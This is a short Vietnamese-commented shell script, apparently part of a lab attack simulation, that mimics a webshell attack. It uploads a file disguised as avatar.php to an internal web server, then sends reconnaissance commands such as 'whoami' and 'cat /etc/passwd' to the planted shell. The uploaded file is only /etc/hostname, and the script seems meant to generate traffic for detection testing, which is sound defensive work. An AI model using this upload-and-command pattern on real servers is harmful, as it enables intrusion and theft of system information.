#!/bin/sh
# KỊCH BẢN 8 — Cài webshell lên web server rồi gọi lệnh (mophong-attacker gọi; tệp được "thả" lên WEB01)
SRC=${SRC:-10.66.0.200}
curl -s -o /dev/null --interface $SRC -A "Mozilla/5.0" -F "file=@/etc/hostname;filename=avatar.php" http://10.66.0.10/upload.php
echo "[*] (mô phỏng) webshell đã được ghi vào /uploads/avatar.php trên WEB01"
for c in id whoami "uname -a" "cat /etc/passwd" "ls -la /var/www"; do
  curl -s -o /dev/null --interface $SRC -A "Mozilla/5.0" -G --data-urlencode "c=$c" http://10.66.0.10/uploads/avatar.php; sleep 2
done
echo "[+] Đã gọi webshell 5 lần"
